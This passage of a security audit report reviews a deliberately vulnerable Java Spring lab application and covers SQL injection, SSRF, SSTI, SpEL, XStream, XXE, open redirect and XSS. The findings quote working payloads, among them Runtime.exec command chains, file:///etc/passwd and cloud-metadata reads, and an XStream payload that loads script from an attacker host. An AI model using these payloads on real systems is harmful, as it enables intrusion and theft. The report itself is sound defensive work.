        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        String cmd = String.format("load(\"%s\")", jsurl);
        engine.eval(cmd, bindings);
    }
```
- **Explanation**: The `jsurl` parameter is interpolated into a JavaScript `load(...)` call and evaluated by the Nashorn engine. Nashorn's `load()` fetches the URL over the network (SSRF against internal services, including `file://` local files) and then executes the retrieved script with full Java interop, e.g. `java.lang.Runtime.getRuntime().exec("...")`. The URL is also injected without escaping quotes, so a value containing `"` breaks out of the string literal and allows direct code injection, e.g. `jsurl=");java.lang.Runtime.getRuntime().exec("id");//`.

### [MEDIUM] Exception Details Leaked to Client
- **File**: `src/main/java/org/oychou/controller/Rce.java:53`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (Exception e) {
            return e.toString();
        }
```
- **Explanation**: Raw exception messages (including stack-derived information such as file paths, class names, and command output) are returned in the HTTP response body. This aids attackers in fingerprinting the environment and refining exploitation of the RCE endpoints above.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC query
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL string executed via `Statement`. An unauthenticated attacker can send `username=joychou' or '1'='1` to dump all rows of the `users` table (including the `password` column, which is returned in the HTTP response body), or use `UNION SELECT` to read arbitrary tables/columns, or stacked queries to modify data. The full raw SQL is also written to the application log, leaking injected payloads and query structure.

### [CRITICAL] SQL Injection through misused PreparedStatement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);

logger.info(st.toString());
ResultSet rs = st.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` is used, the user input is embedded into the SQL text before preparation, so the `?` placeholder protection is completely bypassed. This is functionally identical to the plain `Statement` case: `?username=joychou' or '1'='1` returns every user row with passwords, and `UNION`/`ORDER BY`/time-based blind payloads allow full database extraction. The false sense of safety from `PreparedStatement` makes this variant particularly dangerous during review.

### [HIGH] SQL Injection via MyBatis `${}`-based mapper invocation (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The raw request parameter is passed to a MyBatis mapper method that (per the accompanying javadoc `select * from users where username = 'joychou' or '1'='1'`) uses string substitution (`${username}`) instead of a bound parameter (`#{username}`). The attacker controls the final SQL text, enabling authentication bypass, full-table/column extraction via `UNION SELECT`, and blind/boolean/time-based extraction. The endpoint returns `List<User>` objects, so extracted rows (including password fields) are serialized back to the client.

### [HIGH] SQL Injection via MyBatis LIKE-clause mapper invocation (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: Same pattern as vuln01 but with a `LIKE` clause (`select * from users where username like '%joychou' or '1'='1%'`). Because the wildcard and quotes are attacker-controlled, the payload `x%' or '1'='1` matches all rows, and `UNION SELECT` payloads can be appended to exfiltrate arbitrary data from the database.

### [HIGH] SQL Injection via MyBatis ORDER BY mapper invocation (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is injected into an `ORDER BY` clause via MyBatis `${}` substitution (`select * from users order by id desc-- asc`). Since `ORDER BY` cannot be parameterized, the value must be whitelisted. Here an attacker can supply `sort=id desc--` to comment out the rest of the query, or use subqueries such as `sort=(select if(substring(password,1,1)='a',sleep(5),0) from users limit 1)` for time-based blind extraction of password hashes, or `sort=id, (select ...)` for error-based extraction.

### [MEDIUM] Blacklist-based SQL filter used as sole defense for ORDER BY injection
- **File**: `src/main/java/org/joychou/controller/SQLI.java:242`
- **CWE**: CWE-184
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/sec04")
public List<User> mybatisOrderBySec04(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(SecurityUtil.sqlFilter(sort));
}
```
- **Explanation**: The "secure" variant relies on `SecurityUtil.sqlFilter`, a blacklist that strips keywords such as `select`/`union`. Blacklist filtering of SQL is inherently bypassable (case mixing, `/*!*/` MySQL version comments, whitespace/encoding tricks, `if()`/`case`/`order by` based blind techniques, or simply nested subqueries using non-blacklisted keywords) and, critically, the filter is applied to the value only — the surrounding query structure is still built with `${}`. The correct fix is a strict whitelist of allowed column names. As implemented, this endpoint remains a likely injection point.

### [MEDIUM] Sensitive data exposure: password column returned to unauthenticated clients
- **File**: `src/main/java/org/joychou/controller/SQLI.java:70`
- **CWE**: CWE-200
- **Evidence**:
```java
String res_name = rs.getString("username");
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
```
- **Explanation**: Both the vulnerable and "secure" JDBC endpoints read the `password` column and return it in the HTTP response body (and log it at INFO level). Combined with the injection flaws above, this allows an attacker to harvest every stored credential in the `users` table, and even in the parameterized variant any authenticated-or-not caller can read password hashes for a guessed username. Password material should never be selected or serialized to the client.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Unrestricted SSRF / arbitrary local file read via `URL.openStream()`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/openStream")
    public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
        InputStream inputStream = null;
        OutputStream outputStream = null;
        try {
            String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
            // download
            response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);

            URL u = new URL(url);
            int length;
            byte[] bytes = new byte[1024];
            inputStream = u.openStream(); // send request
            outputStream = response.getOutputStream();
            while ((length = inputStream.read(bytes)) > 0) {
                outputStream.write(bytes, 0, length);
            }
```
- **Explanation**: The `url` parameter is passed straight to `new URL(url).openStream()` with no scheme allow-list, no host/IP validation and no SSRF hook. The endpoint is reachable by any unauthenticated caller. An attacker can read local files (`/ssrf/openStream?url=file:///etc/passwd`, `file:///proc/self/environ` to steal credentials) and reach internal-only network resources (`http://127.0.0.1:8080/...`, `http://169.254.169.254/latest/meta-data/iam/security-credentials/` on cloud hosts), with the response body streamed back to the client. This is a full read-SSRF with local file disclosure.

### [HIGH] SSRF / local file disclosure through `URLConnection` (no validation)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```java
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The user-supplied `url` is fetched with `URLConnection` without any protocol or destination filtering. `URLConnection` supports `file://`, `ftp://`, `jar:`, `netdoc:` etc., so `?url=file:///etc/passwd` returns the contents of local files, and `?url=http://127.0.0.1:6379/` or cloud metadata endpoints allows probing of internal services. The response body is returned verbatim to the attacker.

### [HIGH] SSRF / local file disclosure through `HttpURLConnection` (no validation)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpURLConnection/vuln")
    public String httpURLConnectionVuln(@RequestParam String url) {
        return HttpUtils.HttpURLConnection(url);
    }
```
- **Explanation**: Identical issue to the previous endpoint: arbitrary URL is opened by `HttpURLConnection` with no scheme/host validation and no SSRF protection hook. Allows `file://` local file reads and requests to internal services/metadata endpoints, with the body returned to the caller.

### [HIGH] SSRF via Apache HttpAsyncClient without validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpSyncClients/vuln")
    public String HttpSyncClients(@RequestParam("url") String url) {
        return HttpUtils.HttpAsyncClients(url);
    }
```
- **Explanation**: The attacker-controlled `url` is passed to the async HTTP client with no allow-list of hosts/IPs and no protocol restriction. The server can be used as a proxy to reach internal-only hosts (e.g. `http://127.0.0.1:8080/actuator/env`, `http://169.254.169.254/`) and the response is returned to the client, enabling internal service enumeration and credential theft from cloud metadata.

### [HIGH] SSRF via `RestTemplate` with user-controlled target URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln1")
    public String RestTemplateUrlBanRedirects(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttpBanRedirects(url, headers);
    }


    @GetMapping("/restTemplate/vuln2")
    public String RestTemplateUrl(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttp(url, headers);
    }
```
- **Explanation**: Both endpoints pass the request parameter directly as the `RestTemplate` target URL, with no scheme/host/IP validation and no SSRF hook. `vuln2` additionally follows redirects by default, so even a superficially "safe" external URL can redirect to `http://127.0.0.1/...` or `file://`. The response content is echoed back, allowing internal service access and metadata credential disclosure.

### [HIGH] SSRF via Hutool `HttpUtil.get` without validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/hutool/vuln")
    public String hutoolHttp(String url){
        return HttpUtil.get(url);
    }
```
- **Explanation**: The URL is fully attacker-controlled and passed to Hutool's HTTP client with no destination filtering. The server performs requests to arbitrary internal hosts/ports and returns the body, enabling port scanning of internal networks and access to cloud metadata services.

### [MEDIUM] DNS-rebinding / TOCTOU bypass of SSRF check
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-367
- **Evidence**:
```java
    @GetMapping("/dnsrebind/vuln")
    public String DnsRebind(String url) {
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
    }
```
- **Explanation**: The URL is validated in one resolution step and then fetched in a separate step. An attacker controlling a DNS server can serve a public IP for the validation lookup and an internal IP (e.g. `127.0.0.1` or `169.254.169.254`) for the subsequent request (DNS rebinding), bypassing the check. Additionally, setting the global JVM property `networkaddress.cache.negative.ttl` to `0` weakens DNS caching for the whole application, making such rebinding easier and degrading caching performance globally.

### [MEDIUM] Response header injection via attacker-controlled `content-disposition` filename
- **File**: `src/main/java/org/joychou/controller/SSRF.java:123`
- **CWE**: CWE-113
- **Evidence**:
```java
            String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
            // download
            response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: The filename is derived directly from the unvalidated `url` parameter and injected into a response header without sanitization or quoting. A URL containing CRLF sequences (e.g. `?url=http://a/%0d%0aSet-Cookie:%20admin=true`) or quotes can inject additional response headers or split the response (HTTP response splitting), depending on the servlet container's header validation. The value should be sanitized/quoted and the filename derived from a server-controlled name.

### [MEDIUM] Unauthenticated exposure of deliberately vulnerable SSRF endpoints
- **File**: `src/main/java/org/joychou/controller/SSRF.java:27`
- **CWE**: CWE-306
- **Evidence**:
```java
@RestController
@RequestMapping("/ssrf")
public class SSRF {
```
- **Explanation**: The whole controller is exposed as a REST endpoint with no authentication or authorization annotations, and it deliberately ships unprotected request-forwarding primitives (`/urlConnection/vuln`, `/HttpURLConnection/vuln`, `/HttpSyncClients/vuln`, `/restTemplate/vuln1|vuln2`, `/hutool/vuln`, `/openStream`, `/dnsrebind/vuln`). If this application is deployed beyond a local lab, any internet client can use the server as an SSRF proxy to reach internal infrastructure and cloud metadata endpoints. These endpoints should be removed or gated behind strong authentication and network egress controls.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) via Apache Velocity leading to Remote Code Execution
- **File**: `src/main/java/org/oychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();

    context.put("author", "Elliot A.");
    context.put("address", "217 E Broadway");
    context.put("phone", "555-1337");

    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The `template` request parameter is passed verbatim into `Velocity.evaluate()` as the template source. There is no sandboxing, no `SecureIntrospector`/uberspect restriction, and no validation of the incoming template, so an attacker fully controls the Velocity template that is compiled and executed server-side.

  Velocity's default introspector permits access to any public method of any object reachable from the context (and to `java.lang.Class` objects obtained via reflection), which makes the classic gadget chain directly usable, e.g.:

  ```
  GET /ssti/velocity?template=%23set($e=%22e%22);$e.getClass().forName(%22java.lang.Runtime%22).getMethod(%22getRuntime%22,null).invoke(null,null).exec(%22id%22)
  ```

  The attacker can therefore instantiate `java.lang.Runtime`, invoke arbitrary methods through reflection, and execute arbitrary OS commands (or read/write files, spawn reverse shells) with the privileges of the application process. The endpoint is unauthenticated and reachable over plain HTTP, so this is unauthenticated RCE. The fact that the rendered output is discarded into a `StringWriter` does not mitigate the issue — the side effect (command execution) already happened during evaluation.

  Remediation: never evaluate user-supplied strings as templates. If dynamic templates are required, use a sandboxed engine (e.g. Velocity with `SecureIntrospector` plus a restricted `Uberspect`/class allow-list, or a non-reflective template engine such as Thymeleaf/Jinjava in restricted mode), and/or restrict the endpoint behind authentication and authorization.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] Remote Code Execution via SpEL Injection (untrusted expression parsing)
- **File**: `src/main/java/org/oychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```java
    @RequestMapping("/spel/vuln1")
    public String spel_vuln1(String value) {
        ExpressionParser parser = new SpelExpressionParser();
        return parser.parseExpression(value).getValue().toString();
    }
```
- **Explanation**: The HTTP request parameter `value` is passed directly to `SpelExpressionParser.parseExpression()` and evaluated with the default `StandardEvaluationContext`, which permits arbitrary type references, method invocation, and static method calls. An attacker can send a request such as `GET /spel/vuln1?value=T(java.lang.Runtime).getRuntime().exec('id')` (or `new java.lang.ProcessBuilder(...).start()`) to execute arbitrary OS commands on the server with the privileges of the application process, leading to full server compromise, data theft, and lateral movement.

### [CRITICAL] Remote Code Execution via SpEL Template Injection
- **File**: `src/main/java/org/oychou/controller/SpEL.java:40`
- **CWE**: CWE-917
- **Evidence**:
```java
    @RequestMapping("spel/vuln2")
    public String spel_vuln2(String value) {
        StandardEvaluationContext context = new StandardEvaluationContext();
        SpelExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(value, new TemplateParserContext());
        Object x = expression.getValue(context);    // trigger vulnerability point
        return x.toString();   // response
    }
```
- **Explanation**: The attacker-controlled `value` parameter is parsed as a SpEL template and evaluated in a fully featured `StandardEvaluationContext`. By supplying `#{T(java.lang.Runtime).getRuntime().exec('...')}` the attacker bypasses the template syntax requirement and reaches the same arbitrary-method-invocation sink, achieving remote command execution. The result of the expression is even echoed back in the HTTP response, which can be used to exfiltrate command output (e.g., reading files via `new java.io.File('/etc/passwd').text` or `T(java.lang.Runtime).getRuntime().exec('cat /etc/passwd')`).

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via unvalidated `redirect:` view name
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-34`
- **CWE**: CWE-601
- **Evidence**:
```java
    @GetMapping("/redirect")
    public String redirect(@RequestParam("url") String url) {
        return "redirect:" + url;
    }
```
- **Explanation**: The `url` request parameter is concatenated directly into a Spring `redirect:` view name with no whitelist/validation. An attacker crafts a link such as `http://host/urlRedirect/redirect?url=https://evil.example/phish` and the server issues a 302 to the attacker-controlled host. Victims who trust the legitimate domain are silently redirected to phishing/malware pages, enabling credential theft. The `SecurityUtil.checkURL` whitelist used in the "safe" variant is never applied here.

### [HIGH] Open Redirect via `Location` response header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:42-46`
- **CWE**: CWE-601
- **Evidence**:
```java
    @RequestMapping("/setHeader")
    @ResponseBody
    public static void setHeader(HttpServletRequest request, HttpServletResponse response) {
        String url = request.getParameter("url");
        response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
        response.setHeader("Location", url);
    }
```
- **Explanation**: The user-controlled `url` parameter is written straight into the `Location` header of a 301 response, with no scheme/host whitelist check. `http://host/urlRedirect/setHeader?url=https://evil.example` produces a permanent (301, browser-cached) redirect to an arbitrary external site, which is a stronger phishing primitive than a 302 because browsers and proxies cache it. If the container does not strip CR/LF from header values, the same parameter also allows HTTP response splitting/header injection.

### [HIGH] Open Redirect via `HttpServletResponse.sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-57`
- **CWE**: CWE-601
- **Evidence**:
```java
    @RequestMapping("/sendRedirect")
    @ResponseBody
    public static void sendRedirect(HttpServletRequest request, HttpServletResponse response) throws IOException {
        String url = request.getParameter("url");
        response.sendRedirect(url); // 302 redirect
    }
```
- **Explanation**: `sendRedirect` is called with the raw request parameter. `http://host/urlRedirect/sendRedirect?url=https://evil.example/login` makes the server issue a 302 to an attacker-chosen absolute URL. This endpoint is the unvalidated twin of the `/sendRedirect/sec` "safe" method in the same class, proving the whitelist is intentionally bypassable and exploitable for phishing/redirect-based OAuth token theft.

### [MEDIUM] Unvalidated internal request dispatch (arbitrary internal forward / filter bypass)
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:66-74`
- **CWE**: CWE-441
- **Evidence**:
```java
    @RequestMapping("/forward")
    @ResponseBody
    public static void forward(HttpServletRequest request, HttpServletResponse response) {
        String url = request.getParameter("url");
        RequestDispatcher rd = request.getRequestDispatcher(url);
        try {
            rd.forward(request, response);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
```
- **Explanation**: The `url` parameter is passed unvalidated to `getRequestDispatcher()`. An attacker can supply an arbitrary application-relative path (e.g. `url=/admin/deleteAll`) and the request is forwarded internally, reaching controllers that are normally protected by URL-pattern based Spring Security filter rules, since the forward is not re-evaluated by the security filter chain in the same way as a direct request. This yields an access-control bypass / unauthorized internal endpoint invocation, and the swallowed exception (printed only to stdout) hides failures from monitoring.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unencoded request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `xss` request parameter is taken directly from the query string and echoed back into the HTTP response body with no output encoding and no sanitisation (contrast with the `encode()` helper used by the `/xss/safe` handler). An attacker can craft a link such as `http://host/xss/reflect?xss=<script>alert(document.cookie)</script>` and deliver it to a victim; when the victim's browser renders the response as HTML (the handler does not pin a safe content type, and any deployment/proxy that serves the body as `text/html`, or any client that renders the body in a DOM/HTML context, executes the injected script in the origin of the application), leading to session hijacking, CSRF-token theft or arbitrary actions performed as the victim. The value is also fully attacker-controlled, so payloads such as `<img src=x onerror=...>` work as well.

### [MEDIUM] Stored XSS via unencoded cookie value
- **File**: `src/main/java/org/joychou/controller/XSS.java:57`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: The value stored in the `xss` cookie by `/xss/stored/store` is written verbatim into the response body of `/xss/stored/show`. The stored payload (e.g. `<script>alert(1)</script>`) is persisted in the victim's browser cookie and replayed on every subsequent request to `/xss/stored/show`, so the malicious script is served repeatedly to any client that reads the endpoint — a persistent/stored XSS primitive that can be used to attack other users if the cookie is shared or set on a shared domain, and to bypass naive input filters by splitting the payload across the store/show steps.

### [LOW] Session cookie created without Secure / HttpOnly flags
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-614 / CWE-1004
- **Evidence**:
```java
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
```
- **Explanation**: The cookie is created with only a name and value, so the `Secure` and `HttpOnly` attributes are absent. The cookie will therefore be transmitted over plain HTTP (allowing interception on an unencrypted network) and is readable by JavaScript (as demonstrated by the XSS handlers in this same file), which turns any XSS in the application into direct cookie theft. Additionally, the raw user input is used as the cookie value without validation, which can throw `IllegalArgumentException` for characters such as `;` or whitespace, and the cookie is set without an explicit `Path`/`SameSite`, weakening cookie scoping and CSRF protections.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream Deserialization Enables Remote Code Execution
- **File**: `src/main/java/org/oychou/controller/XStreamRce.java:27`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The controller reads an attacker-controlled XML body (`WebUtils.getRequestBody(request)`) and deserializes it with XStream after explicitly granting `AnyTypePermission.ANY`, which removes the type whitelist/security framework entirely. XStream's `fromXML` will instantiate arbitrary classes named in the XML payload and, depending on the classpath gadgets, invoke their setters/constructors — a well-known RCE vector (e.g. `java.lang.ProcessBuilder`/`Runtime.exec` chains, `javax.script.ScriptEngineManager`, or Spring/commons-collections gadgets present in the application's dependencies). An unauthenticated POST to `/xstream` with a crafted payload such as:

```xml
<map>
  <entry>
    <string>javax.script.ScriptEngineManager</string>
    <string>http://attacker/evil.js</string>
  </entry>
</map>
```

results in remote code execution on the server under the application's OS account. The comment claiming "update xstream to 1.4.11" is not a mitigation: `AnyTypePermission.ANY` explicitly disables the security framework added in 1.4.7+, so the vulnerability remains exploitable regardless of the XStream version. The fix is to remove `addPermission(AnyTypePermission.ANY)` and instead configure an explicit allow-list of permitted types (or use a data-binding DTO approach), plus restrict access to the endpoint with authentication/authorization.

## src/main/java/org/joychou/controller/XXE.java

### [CRITICAL] XML External Entity Injection in XMLReader endpoint (no parser hardening)
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The request body is parsed by a default `XMLReader` with no restrictions on DTDs or external entities. An attacker who POSTs a payload such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>` gets local file disclosure (or SSRF to internal hosts via `http://`/`gopher://` system identifiers). The endpoint is unauthenticated and reachable at `POST /xxe/xmlReader/vuln`.

### [CRITICAL] XML External Entity Injection in SAXBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` is created with default settings (external entities and DOCTYPE declarations enabled). Attacker-controlled XML submitted to `POST /xxe/SAXBuilder/vuln` can define external entities pointing to `file:///` or internal HTTP endpoints, enabling local file read, SSRF, and denial of service via entity expansion ("billion laughs").

### [CRITICAL] XML External Entity Injection in dom4j SAXReader endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The dom4j `SAXReader` is used without disabling DTDs/external entities. A crafted payload posted to `POST /xxe/SAXReader/vuln` (e.g. `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>`) causes the server to read local files and return/act on their content, or issue outbound requests to attacker-controlled or internal hosts (SSRF).

### [CRITICAL] XML External Entity Injection in SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: `SAXParserFactory` is instantiated with default (insecure) settings, so external general/parameter entities are resolved. Unauthenticated XML posted to `POST /xxe/SAXParser/vuln` yields file disclosure and SSRF; recursive entity definitions also allow memory/CPU exhaustion.

### [CRITICAL] XML External Entity Injection in Apache Commons Digester endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: `Digester` is created with default rules and default parser settings (external entities enabled). A malicious XML body posted to `POST /xxe/Digester/vuln` can reference external entities, enabling arbitrary local file read and SSRF from the server.

### [CRITICAL] XML External Entity Injection in DocumentBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The default `DocumentBuilderFactory` resolves external entities and processes DTDs. The parsed node text is echoed back in the HTTP response (`buf.append(... node.getTextContent())`), so this is a full out-of-band-free XXE file disclosure: posting `<!DOCTYPE x [<!ENTITY x SYSTEM "file:///etc/passwd">]><x>&x;</x>` to `POST /xxe/DocumentBuilder/vuln` returns the file content directly to the attacker.

### [HIGH] XInclude-based XXE / SSRF in DocumentBuilder XInclude endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: With `setXIncludeAware(true)`, an attacker can bypass DOCTYPE-based entity defenses by using XInclude: `<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" href="file:///etc/passwd" parse="text"/>`. The included content is pulled into the document and processed (and logged) by the server, allowing local file disclosure and SSRF to internal services via `http://` hrefs.

### [HIGH] "Secured" XInclude endpoint still vulnerable to XInclude file read/SSRF
- **File**: `src/main/java/org/joychou/controller/XXE.java:317`
- **CWE**: CWE-611
- **Evidence**:
```java
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
```
- **Explanation**: The fix only disables DOCTYPE/external entities; XInclude processing remains enabled, so the endpoint at `POST /xxe/DocumentBuilder/xinclude/sec` is still exploitable with `xi:include` to read local files or issue SSRF requests. `setXIncludeAware(false)` (or blocking external XInclude resolution) is required.

### [HIGH] XML External Entity Injection in XMLReader (SAXParser-backed) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: A second `XMLReader` instance is obtained from an unhardened `SAXParserFactory`, so external entities are resolved. Posting a DOCTYPE/ENTITY payload to `POST /xxe/XMLReader/vuln` allows file disclosure and SSRF.

### [MEDIUM] Potential XXE in XMLBeam payload binding (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
    }catch (Exception e){
```
- **Explanation**: The request body is bound to an XMLBeam-projected payload (`@XBRead("//userName")`). XMLBeam versions <= 1.0.4 are vulnerable to XXE (CVE-2018-1259) when deserializing XML request bodies, because the underlying document is parsed without disabling external entities. If the project depends on an affected `xmlbeam` version, an attacker POSTing `application/xml` with an external entity to `POST /xxe/xmlbeam/vuln` can read local files and have them reflected in the `hello, %s!` response. Verify the `xmlbeam` dependency version and upgrade to >= 1.0.5.

### [LOW] Internal exception details returned to client
- **File**: `src/main/java/org/joychou/controller/XXE.java:259`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    e.printStackTrace();
    logger.error(e.toString());
    return e.toString();
}
```
- **Explanation**: Returning raw exception messages (which may include parser errors, file paths, system identifiers, and stack details) to the remote caller leaks internal implementation information useful for refining XXE/SSRF payloads. The same pattern appears at line 425 (`e.printStackTrace()`).

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) injection when parsing uploaded OOXML workbook
- **File**: `src/main/java/org/oychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
@ResponseBody
public String ooxml_xxe(MultipartFile file) throws IOException {
    XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
